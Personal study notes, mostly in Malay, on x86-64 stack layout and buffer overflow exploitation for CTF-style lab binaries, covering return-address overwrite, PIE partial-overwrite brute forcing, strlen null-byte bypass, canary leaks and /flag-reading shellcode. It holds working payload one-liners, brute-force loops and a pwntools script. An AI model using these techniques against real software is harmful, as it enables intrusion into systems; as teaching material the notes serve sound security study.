# Stack Frame & Buffer Overflow — Notes

---

## 1. .text vs Stack vs Registers — Jangan Keliru

Tiga tempat berbeza dalam memori, tiga fungsi berbeza:

```text
┌─────────────────────────────────────────────────────────────┐
│  1. .text (RAM)          │  Izin: R-X (execute, tak tulis)  │
│                          │                                   │
│  0x555551a5: mov rbp,rsp │  ← Instructions duduk sini       │
│  0x555551a9: lea rsi,...  │  ← "disas challenge" tunjuk ni  │
│  0x555551ad: call read   │                                   │
│  0x555551b2: ret         │                                   │
├─────────────────────────────────────────────────────────────┤
│  2. CPU Registers        │  Poket dalam cip CPU (bukan RAM) │
│                          │                                   │
│  RIP = 0x555551a9        │  ← Tunjuk next instruction       │
│  RBP = 0x7fffffffe150   │  ← Tunjuk lantai stack frame     │
│  RSI = 0x7fffffffe110   │  ← Tunjuk buffer dalam stack     │
├─────────────────────────────────────────────────────────────┤
│  3. Stack (RAM)          │  Izin: RW- (data, tak execute)   │
│                          │                                   │
│  0x7fffffffe158: 0x55555090  ← Return Address (target kita) │
│  0x7fffffffe150: 0x7ffe170   ← Saved RBP                   │
│  0x7fffffffe110: [ input ]   ← Buffer (data kita masuk sini)│
└─────────────────────────────────────────────────────────────┘
```

**Layout penuh dalam RAM (Low → High address):**

```text
▲  LOW ADDRESS (0x400000 lebih kurang)
│
│  ┌──────────────┐  Izin: R-X
│  │    .text     │  Instructions (kod program) — disas tunjuk ni
│  ├──────────────┤  Izin: R--
│  │   .rodata    │  Read-only data — string literal, contoh: "You win!\n"
│  ├──────────────┤  Izin: RW-
│  │    .data     │  Global/static variables yang dah ada nilai awal
│  ├──────────────┤  Izin: RW-
│  │    .bss      │  Global/static variables yang belum ada nilai (auto zero)
│  ├──────────────┤
│  │              │
│  │     Heap     │  malloc() / heap buffer — membesar ke BAWAH (high address)
│  │      ↓       │
│  │              │
│  │    (gap)     │
│  │              │
│  │      ↑       │
│  │    Stack     │  Local variables, saved rbp, return address
│  │              │  membesar ke ATAS (low address)
│  ├──────────────┤
│  │  argv/envp   │  String data (PATH=..., ./program)
│
▼  HIGH ADDRESS (0x7fffffffffff lebih kurang)
```

**Ringkas tiap section:**

| Section | Izin | Isi |
| :--- | :--- | :--- |
| `.text` | R-X | Instructions — semua `mov`, `lea`, `call`, `ret` |
| `.rodata` | R-- | String literals — `"You win!"`, format strings `%d` |
| `.data` | RW- | Global vars dengan nilai — `int x = 5;` |
| `.bss` | RW- | Global vars tanpa nilai — `int x;` (auto 0) |
| Heap | RW- | `malloc()` — grows down (ke high address) |
| Stack | RW- | Local vars, saved rbp, return address — grows up (ke low address) |

**Normal confusion:** `disas challenge` dalam GDB tunjuk instructions dalam `.text` — **bukan** apa yang ada dalam stack. Stack cuma simpan data (nilai, pointer, return address).

**Aliran shellcode injection:**
1. Kita tulis shellcode ke dalam **stack** (via buffer overflow)
2. Overwrite **return address** (dalam stack) untuk tunjuk ke shellcode tadi
3. `ret` → CPU load return address ke **RIP**
4. RIP tunjuk ke stack → CPU cuba execute bytes kat situ

Sebab itu ada **NX bit** (No-Execute) — stack diset RW- (tak boleh execute). Kalau NX aktif, shellcode dalam stack akan crash. Kena guna teknik lain (ROP).

---

## 2. lea vs mov — Buffer atau Pointer?

Bila tengok assembly, boleh tahu sama ada `[rbp-X]` tu buffer sebenar atau pointer ke heap:

```asm
; BUFFER kat stack — lea ambil address itu sendiri
lea rax, [rbp-0x40]          ; rax = alamat [rbp-0x40]
mov rsi, rax
call read@plt                 ; read baca terus ke stack [rbp-0x40]
```

```asm
; POINTER ke heap — mov load nilai 8 bytes dari situ
mov rax, QWORD PTR [rbp-0x10]  ; rax = nilai dalam [rbp-0x10] = heap address
mov rsi, rax
call read@plt                   ; read baca ke heap, bukan stack
```

**Ringkas:**
- `lea rax, [rbp-X]` → buffer ada kat stack, address = `rbp-X`
- `mov rax, QWORD PTR [rbp-X]` → pointer, nilai dalam `[rbp-X]` adalah address lain (heap)

Penting bila kira offset overflow — kalau pointer ke heap, kena cari `memcpy` destination untuk tahu stack buffer sebenar:

```text
(gdb) disas challenge
; cari:
lea rax, [rbp - 0x??]   ← stack buffer destination
mov rdi, rax
call memcpy@plt

; offset = 0x?? + 8
```

---

## 2. Core Registers

| Register | Role |
| :--- | :--- |
| `rip` | Instruction Pointer — next instruction CPU nak execute (dari `.text`) |
| `rsp` | Stack Pointer — puncak stack (low address). Bergerak setiap push/pop/call/ret |
| `rbp` | Base Pointer — lantai frame semasa. Diam sebagai titik rujukan untuk local vars |

**Arah penting:**
- Stack membesar ke atas → `low address` (nilai makin kecil)
- Input buffer tulis ke bawah → `high address` (makin besar, melimpah ke arah `rbp` & return address)

---

## 2. Full Stack Layout

```text
▲  LOW ADDRESS — puncak stack (siling)
│
│  0x0f68 | [ ... ruang kosong ...          ]  ← rsp (lepas sub rsp, 0x50)
│  0x0f78 | [ input[0]                      ]  ← [rbp - 0x40] (mula read() tulis sini)
│          | [   │                          ]
│          | [   ▼ input tulis ke bawah     ]
│  0x0fa8 | [ win_variable (4B) + pad (4B)  ]  ← [rbp - 0x10]
│  0x0fb0 | [ Stack Canary (8B)             ]  ← [rbp - 0x08]  (LSB selalu 0x00)
│  --------┼----------------------------------  ← garisan lantai frame
│  0x0fb8 | [ Saved RBP (8B)               ]  ← [rbp + 0x00]  (push rbp masa prologue)
│  0x0fc0 | [ Return Address / RIP (8B)    ]  ← [rbp + 0x08]  (push oleh call)
│          | [ frame main() & _start       ]
│  0x0fe8 | [ argc                         ]
│  0x0ff0 | [ argv                         ]
│  0x1000 | [ envp                         ]  ← OS setup sebelum _start
│
▼  HIGH ADDRESS — pangkal stack (lantai asal)
```

---

## 3. Stack Lifecycle Step-by-Step

**1. Before `_start` (Kernel setup):**
OS letak `envp`, `argv`, `argc` kat high address, set `rsp` tepat kat atas `argc`.

**2. `call func` (function call):**
CPU auto buat `push rip` — simpan return address (next instruction dalam caller) ke stack. `rsp` turun 8.

**3. Function prologue (masuk function):**
```asm
push rbp          ; simpan rbp lama
mov rbp, rsp      ; set lantai frame baru
sub rsp, 0x50     ; buka ruang local variables (rsp naik ke low address)
```

**4. Input & overflow (`read` / `gets`):**
Data ditulis dari `[rbp - 0x40]` ke bawah (high address). Kalau takde had panjang, boleh melanggar `win_variable` → `canary` → `saved rbp` → `return address`.

**5. Function epilogue (keluar function):**
```asm
leave    ; = mov rsp, rbp  +  pop rbp  (buang local vars, pulih rbp lama)
ret      ; = pop rip  (ambil return address, lompat ke sana)
```

---

## 4. Buffer Overflow — Offset Calculation

Cari offset buffer input ke target variable dalam GDB:

```text
(gdb) disas challenge       # tengok [rbp - X] untuk buffer (rsi) dan target var
(gdb) p 0x40 - 0x10        # offset = beza dua offsets tu (= 48 bytes)
```

Contoh layout:
```text
[rbp - 0x40]  ← input buffer mula di sini
[rbp - 0x10]  ← win_variable duduk di sini

offset = 0x40 - 0x10 = 0x30 = 48 bytes
→ tulis 48 bytes padding, lepas tu nilai yang nak overwrite
```

---

## 5. Important Mechanics

### Padding & Alignment

CPU 64-bit baca RAM dalam blok 4 bytes atau 8 bytes. Compiler insert padding supaya variables duduk kat aligned address:

```text
char input[32]  → tamat kat [rbp - 0x26]
                   compiler tambah 2 bytes padding
int win_var     → mula kat [rbp - 0x24]  (aligned to 4 bytes)
```

Urutan variables dalam `.c` source tak tentukan order kat stack — selalu semak `[rbp - 0x...]` dalam assembly.

### Stack Canary

8-byte random value antara local vars dan saved rbp. LSB selalu `0x00` (halang leak melalui string functions yang berhenti kat null byte).

Kalau tertimpa semasa overflow → program crash dengan `*** stack smashing detected ***` sebelum `ret` sempat jalan.

```text
[rbp - 0x08]  ← canary (kena tepat sama, tak boleh ubah)
[rbp + 0x00]  ← saved rbp
[rbp + 0x08]  ← return address  ← target overflow
```

### Little-Endian & `\n`

- **LSB** = Least Significant Byte — byte paling kecil nilainya (hujung kanan nombor)
- **MSB** = Most Significant Byte — byte paling besar nilainya (hujung kiri nombor)
- x86-64 simpan bytes terbalik dalam register — LSB kat alamat terendah
- `\n` (Enter) = `0x0a` = 1 byte — kira sebagai input, boleh melimpah masuk ke variable sebelah kalau hantar tepat kat sempadan offset

---

## 6. Function Arguments (sebelum `call`)

```text
rdi (edi)  → arg 1
rsi        → arg 2  (dalam read() = alamat buffer)
rdx (edx)  → arg 3  (dalam read() = max bytes)
```

Semak dalam GDB sebelum `call read@plt`:
```text
(gdb) info registers rdi rsi rdx
```

---

## 7. Quick Exploit Workflow

```bash
# 1. analyse binary
gdb /challenge/target
(gdb) disas challenge       # cari offsets

# 2. calculate offset
(gdb) p 0x40 - 0x10        # = 48 bytes

# 3. test overflow
python3 -c 'import sys; sys.stdout.buffer.write(b"A" * 48 + b"\x01\x00\x00\x00")' \
  | /challenge/target

# 4. one-liner kalau target cuma nak nilai tertentu
python3 -c 'print("A" * 49)' | /challenge/target
```

**Kenapa `sys.stdout.buffer.write` bukan `print`?**
`print` auto-append `\n` dan encode as text. `buffer.write` hantar raw bytes terus — penting bila payload ada null bytes atau nilai non-printable.

---

## 8. Control Hijack — Overwrite Return Address

Bila takde `win_variable` dalam stack, target jadi **return address** kat `[rbp + 0x08]`. Bila `ret` jalan, CPU lompat ke address yang kita tulis kat situ.

### Stack semasa overflow

```text
[ LOW ADDRESS ]
┌─────────────────────────────────────────────┐
│  [rbp - 0x60]  'A' * 64   ← buffer mula    │
│  [rbp - 0x20]  'A' * 24   ← buffer habis   │
│  [rbp - 0x08]  'A' * 8    ← saved rbp      │  ← tertimpa
│  [rbp + 0x00]  'A' * 8    ← saved rbp slot │  ← tertimpa
├─────────────────────────────────────────────┤
│  [rbp + 0x08]  0x401196   ← return address │  ← OVERWRITE ni
└─────────────────────────────────────────────┘
[ HIGH ADDRESS ]

Total offset = 0x60 + 8 = 72 bytes padding, lepas tu letak address
```

### Cari address target dalam GDB

```text
(gdb) info functions          # list semua function names + addresses
(gdb) p secret_func           # print address function specific
(gdb) disas secret_func       # tengok assembly dia
```

### Payload

```bash
# raw hex manual (8 bytes, LSB dulu)
python3 -c 'import sys; sys.stdout.buffer.write(b"A" * 72 + b"\x96\x11\x40\x00\x00\x00\x00\x00")' | ./target

# atau guna struct.pack (tak payah terbalik manual)
python3 -c 'import sys, struct; sys.stdout.buffer.write(b"A" * 72 + struct.pack("<Q", 0x401196))' | ./target
```

**Segfault selepas flag tercetak = normal** — `secret_func` dipanggil tanpa `call` yang sah, so masa dia `ret` stack bawahnya ada sampah → crash. Flag dah keluar, tak kisah.

---

## 9. Mid-Function Jump — Bypass Check

Function target ada guard check kat depan:

```c
void auth_win(int key) {
    if (key != 0x9999) return;   // ← check ni kita nak bypass
    // ... print flag
}
```

Kalau lompat ke `auth_win` dari awal, check tu fail (register `edi` tak set `0x9999`). Penyelesaian: lompat terus ke address **selepas** `cmp` + `jne`.

### Cari address selepas check dalam GDB

```text
(gdb) disas auth_win
```

Output contoh:
```text
0x401200 <auth_win>:      push   rbp
0x401201 <auth_win+1>:    mov    rbp, rsp
0x401208 <auth_win+8>:    mov    DWORD PTR [rbp-0x4], edi
0x40120b <auth_win+11>:   cmp    DWORD PTR [rbp-0x4], 0x9999   ← check
0x401212 <auth_win+18>:   jne    0x401235 <auth_win+0x35>      ← lompat keluar
0x401214 <auth_win+20>:   lea    rdi, [rip+0xdf9]              ← TARGET ni
```

Lompat terus ke `0x401214` — skip check sepenuhnya:

```bash
python3 -c 'import sys, struct; sys.stdout.buffer.write(b"A" * 72 + struct.pack("<Q", 0x401214))' | ./target
```

### Stack alignment crash (`movaps`)

Kalau crash sebelum flag keluar — probably stack misaligned. `printf`/`puts` guna `movaps` yang require `rsp` aligned to 16 bytes. Melangkau prologue (`push rbp`) buat `rsp` jadi ganjil.

Fix: selitkan address `ret` instruction kosong sebelum target address:

```text
(gdb) disas       # cari mana-mana `ret` dalam binary
(gdb) x/i 0x401016   # verify it's a ret
```

```bash
# ret gadget dulu, baru target address
python3 -c 'import sys, struct
payload  = b"A" * 72
payload += struct.pack("<Q", 0x401016)   # ret gadget (align stack)
payload += struct.pack("<Q", 0x401214)   # actual target
sys.stdout.buffer.write(payload)' | ./target
```

`ret` extra tu pop 8 bytes dari stack → rsp naik 8 → alignment jadi betul semula.

---

## 10. PIE + ASLR — Partial Overwrite

**PIE** (Position Independent Executable) = binary load kat random base address setiap run. Address semua function berubah, tapi **offset antara function dalam binary tu fixed**.

### Apa yang fixed vs random

```text
Full address = base + offset_dalam_binary

base       → berubah setiap run (ASLR randomize)
offset     → fixed (layout binary tak berubah)

Lower 12 bits (3 hex digits terakhir) → FIXED (page alignment guarantee)
Bit 12-15 (nibble ke-4 dari kanan)   → boleh berubah (bergantung pada base)
```

### Teknik: partial overwrite (2 bytes)

Kalau overwrite **2 bytes je** (bukan 8), 6 bytes atas return address kekal intact — base yang betul masih ada. Kita cuma tukar offset ke target kita.

```text
Original ret addr:  d3 20 15 6b 7c 55 00 00  =  0x0000557c6b1520d3
                    ─────────────────── ────
                    6 bytes ni kekal         tukar 2 bytes ni

Lepas overwrite \x2e\x17:
                    2e 17 15 6b 7c 55 00 00  =  0x0000557c6b15172e
```

### Masalah: nibble ke-4 random

Offset `0x172e` dalam binary. Full address = `base + 0x172e`. Bits 12-15 bergantung pada base, jadi lower 2 bytes boleh jadi mana-mana dari 16 nilai:

```text
0x072e  →  \x2e\x07
0x172e  →  \x2e\x17
0x272e  →  \x2e\x27
...
0xf72e  →  \x2e\xf7
```

### Penyelesaian: brute force 16 nilai

```bash
for x in 07 17 27 37 47 57 67 77 87 97 a7 b7 c7 d7 e7 f7; do
    python3 -c "import sys; sys.stdout.buffer.write(b'A'*OFFSET + bytes.fromhex('XX$x'))" \
    | /challenge/target 2>/dev/null | grep -q "flag" && echo "GOT: $x" && break
done
```

`XX` = lower byte (dari offset target, e.g. `2e` untuk `0x??2e`). Kalau satu round 16 tak kena, loop semula:

```bash
while true; do
    for x in 07 17 27 37 47 57 67 77 87 97 a7 b7 c7 d7 e7 f7; do
        python3 -c "import sys; sys.stdout.buffer.write(b'A'*OFFSET + bytes.fromhex('XX$x'))" \
        | /challenge/target 2>/dev/null | grep -q "flag" && echo "GOT: $x" && exit
    done
done
```

Average ~8 cubaan je dapat (1/16 chance tiap run × 16 nilai per round).

---

## 11. Null Byte Trick — Bypass strlen() Check

Programmer guna `strlen()` untuk check saiz input sebelum copy ke buffer. Tapi `strlen()` berhenti kat `\x00`, manakala `read()` / `memcpy()` guna byte count sebenar.

```c
int received = read(0, tmp_input, size);     // baca semua bytes
size_t string_length = strlen(tmp_input);    // kira sampai \x00 je
assert(string_length < 37);                  // check ni boleh ditipu
memcpy(&data.input, tmp_input, received);    // copy SEMUA bytes dari read()
```

### Cara exploit

Letak `\x00` awal dalam payload → `strlen` nampak pendek → assertion pass → `memcpy` salin semua bytes termasuk overflow payload:

```text
bytes 0-35:   A A A A ... (36 bytes padding)
byte  36:     \x00        ← strlen berhenti sini, nampak 36 sahaja
bytes 37-87:  A A A A ... (51 bytes padding)
bytes 88-89:  \x45\x1c    ← overwrite return address (2 bytes)
```

```bash
python3 -c "import sys; sys.stdout.buffer.write(b'A'*36 + b'\x00' + b'A'*51 + bytes.fromhex('451c'))" \
  | /challenge/target
```

Kalau PIE, brute force nibble ke-4:

```bash
for x in 0 1 2 3 4 5 6 7 8 9 a b c d e f; do
    python3 -c "import sys; sys.stdout.buffer.write(b'A'*36 + b'\x00' + b'A'*51 + bytes.fromhex('45${x}c'))" \
    | /challenge/target 2>/dev/null | grep -q "flag\|win" && echo "GOT: ${x}c45" && break
done
```

### Kenapa ini berlaku dalam real world

**Perbezaan asas:**

| Function | Berhenti bila | Guna untuk |
| :--- | :--- | :--- |
| `strlen()` | jumpa `\x00` | text / string |
| `read()` | dapat N bytes | binary data |
| `memcpy()` | lepas N bytes | binary data |

Bila developer mix dua dunia ni (guna `strlen` untuk check binary data), ada gap.

**Contoh senario nyata:**

1. **File upload handler** — user upload gambar (binary). Programmer check saiz guna `strlen(filename)` tapi copy guna `fread()` count. Letak `\x00` dalam filename → bypass check, overflow buffer nama fail.

2. **Network packet parser** — protocol hantar `[length_byte][data]`. Programmer ignore `length_byte` dan guna `strlen(data)` untuk validate. Attacker hantar packet dengan `\x00` awal → `strlen` nampak kosong, tapi data sebenar masih ada di belakang.

3. **Login form** — `username` field. Programmer check `strlen(username) < 32` untuk elak overflow. Attacker hantar `admin\x00AAAA...` → `strlen` nampak 5 ("admin"), tapi `memcpy` salin semua 36+ bytes ke stack buffer.

**Moral:** Jangan guna `strlen()` untuk check saiz data yang mungkin ada `\x00` dalam tengah-tengah. Guna `read()` return value atau explicit size terus.

---

## 11. Stack Canary Bypass

Canary = nilai random 8 bytes antara local vars dan saved rbp. LSB sentiasa `0x00`. Program check canary sebelum `ret` — kalau berubah, terus crash.

```text
[rbp - 0x48]  ← buffer mula
[rbp - 0x08]  ← canary  (kena kekal sama)
[rbp + 0x00]  ← saved rbp
[rbp + 0x08]  ← return address  ← target
```

### Cara bypass

**Cara 1 — Leak dulu, then overflow**

Kalau binary ada `printf` atau `puts` yang boleh print stack content, kita boleh baca nilai canary sebelum overflow. Steps:

1. Hantar input yang buat program print canary value
2. Baca nilai canary dari output
3. Overflow dengan canary yang betul dalam payload

```text
payload = b"A" * offset_to_canary + canary_value + b"B" * 8 + target_address
```

**Cara 2 — Brute force (fork-based)**

Kalau program buat `fork()` untuk handle setiap connection, canary **sama** untuk semua child processes. Boleh brute force satu byte at a time (256 cubaan je untuk 8 bytes = 2048 total).

**Cara 3 — Format string leak**

Kalau ada `printf(user_input)` tanpa format specifier, boleh guna `%p` atau `%lx` untuk leak stack addresses termasuk canary.

```bash
python3 -c 'print("%p " * 20)' | ./target   # leak 20 stack values
```

### Kenapa LSB canary sentiasa 0x00?

Supaya `strlen()` / `printf()` berhenti kat situ — string functions berhenti bila jumpa null byte. Kalau canary ada `\x00` di depan, string leak dari buffer tak boleh overwrite canary accidentally.

---

## 13. Shellcode — Basics

Shellcode = raw bytes yang CPU execute terus. Kau tulis assembly, compile, extract bytes, inject ke program.

**Syscall table (x86-64):** https://netacoding.com/tools/syscall-table/

### Workflow

```text
1. Tulis assembly (.s file)
2. Assemble → .o
3. Extract .text section (raw bytes je, buang ELF header)
4. Pipe ke program → program copy ke stack → execute
```

### Template: baca /flag dan print

```asm
; push "/flag" ke stack
mov rax, 0x67616c662f    ; "/flag" little-endian
push rax
mov rdi, rsp             ; rdi = pointer ke "/flag"

; open("/flag", 0, 0)
push 2
pop rax                  ; syscall 2 = open
xor rsi, rsi             ; flags = 0 (O_RDONLY)
xor rdx, rdx             ; mode = 0
syscall                  ; fd dalam rax lepas ni

; read(fd, buf, 100)
mov rdi, rax             ; fd
xor rax, rax             ; syscall 0 = read
lea rsi, [rsp]           ; buffer = stack
push 100
pop rdx                  ; count = 100
syscall

; write(1, buf, 100)
push 1
pop rax                  ; syscall 1 = write
push 1
pop rdi                  ; fd = 1 (stdout)
lea rsi, [rsp]           ; buffer sama
push 100
pop rdx
syscall
```

### Kenapa `push/pop` bukan `mov rax, 2`?

Dua sebab:

**1. Avoid null bytes** — `mov rax, 2` jadi bytes `48 c7 c0 02 00 00 00` (ada `\x00`). Filter block null bytes → shellcode terpotong.
`push 2; pop rax` → `6a 02 58` → tiada `\x00` ✓

**2. Saiz shellcode** — `push/pop` = 2-3 bytes. `mov rax, imm64` = 10 bytes. Shellcode kecil = lagi senang inject.

Dalam software engineering biasa, `mov rax, 2` lagi clear dan readable — saiz tak kisah. Shellcode je yang kena obsess dengan bytes.

### NOP Sled (`\x90`)

NOP = No Operation — CPU buat nothing, terus ke next byte. Deretan NOP sebelum shellcode dipanggil **NOP sled**.

```text
Tanpa NOP sled:
[ shellcode ]
  ↑ kena aim return address tepat sini — sikit offset = crash

Dengan NOP sled:
[ \x90 \x90 \x90 ... \x90 ][ shellcode ]
  ↑ aim anywhere dalam kawasan ni — CPU gelongsor sampai shellcode
```

```python
nop_sled = b"\x90" * 200
shellcode = b"..."
payload = nop_sled + shellcode
```

**Kenapa perlu?** Stack address berubah sikit tiap run (ASLR). NOP sled bagi "target area" yang lebih besar — tak perlu aim tepat-tepat.

**Real world:** Kalau exploit web server atau router dari jauh, stack address exact tak diketahui. NOP sled besar (cth 10,000 bytes) tingkatkan chance return address terkena kawasan tu. Zaman 2000-an dulu NOP sled je cukup. Sekarang kena combine dengan teknik lain sebab ASLR + NX bit lebih kuat.

Dalam pwn.college, program bagitahu address setiap run — NOP sled tak kritikal, tapi kena faham konsep untuk dunia sebenar.

### Hantar Dua Input Berasingan ke Program

Bila program buat **dua kali read** (cth: shellcode dulu, pastu overflow payload), kena pastikan first read dapat exactly saiz yang dia minta — kalau tak, dia telan payload sekali sama.

```text
Tanpa padding (shellcode = 60 bytes):
Pipe: [60b shellcode][104b padding][8b addr]
      ↑─────────────────────────────────────── first read(4096) telan semua
      second read: kosong → 0 bytes ❌

Dengan padding (shellcode = 4096 bytes):
Pipe: [4096b shellcode+NOP][1b \n][104b payload]
      ↑──────────────────── first read(4096) ambil ni je
                            ↑────────────────── second read dapat ni ✓
```

**Cara 1 — ljust dalam Python:**

```bash
python3 -c "
import sys
sc = open('shell.raw', 'rb').read()
sc = sc.ljust(0x1000, b'\x90')        # pad dengan NOP sampai 4096 bytes
payload = b'A'*OFFSET + addr
sys.stdout.buffer.write(sc + b'\n' + payload)
" | /challenge/target
```

**Cara 2 — group commands dengan kurungan:**

```bash
(python3 -c "import sys; sys.stdout.buffer.write(open('shell.raw','rb').read().ljust(0x1000, b'\x90'))"; \
 echo; \
 python3 -c "import sys; sys.stdout.buffer.write(b'A'*OFFSET + addr)") \
| /challenge/target
```

`echo` = hantar `\n` untuk "Press enter to continue" prompt.

**Cara 3 — file berasingan:**

```bash
python3 -c "open('sc.bin','wb').write(open('shell.raw','rb').read().ljust(0x1000, b'\x90'))"
python3 -c "open('pay.bin','wb').write(b'A'*OFFSET + addr)"
cat sc.bin <(echo) pay.bin | /challenge/target
```

### Compile Shellcode + pwntools Workflow

**1. Tulis assembly (`shell.s`):**

```asm
.intel_syntax noprefix
.global _start
_start:
    ; ... shellcode ...
```

**2. Compile + extract raw bytes:**

```bash
gcc -nostdlib -static shell.s -o shell.elf
objcopy --dump-section .text=shell.raw shell.elf
```

**3. Hantar dengan pwntools (`solve.py`):**

```python
from pwn import *

context.arch = 'amd64'
context.os = 'linux'

p = process('/challenge/target')

shellcode = open('shell.raw', 'rb').read().ljust(0x58, b'\x90')  # pad to fit
payload = shellcode + p64(0x7fffffffd980)   # p64() auto convert to little-endian
p.send(payload)

print(p.recvall().decode(errors='ignore'))
```

**`p64(addr)`** = auto tukar address ke 8-byte little-endian. Ganti `struct.pack("<Q", addr)`.

**SIGILL (Illegal Instruction)** = CPU execute bytes yang bukan valid instruction. Biasanya bermakna:
- Return address terlalu jauh / salah — CPU execute data bukan shellcode
- Shellcode ada bytes yang tak supported
- Offset silap, CPU execute tengah-tengah instruction

**GDB vs shell address gap:** GDB tambah envp sendiri (`LINES=24`, `COLUMNS=80`) — stack address dalam GDB lebih rendah dari run biasa. Kalau offset silap sikit, cuba tambah/tolak beberapa bytes (cth: +0x50, +0x80).

### Convert ASCII ke hex

```bash
python3 -c "print('/flag'.encode().hex())"
# 2f666c6167

# little-endian untuk push (8 bytes, LSB dulu):
# /flag → 0x67616c662f (5 bytes, padded dengan 00 ke 8 bytes)
```
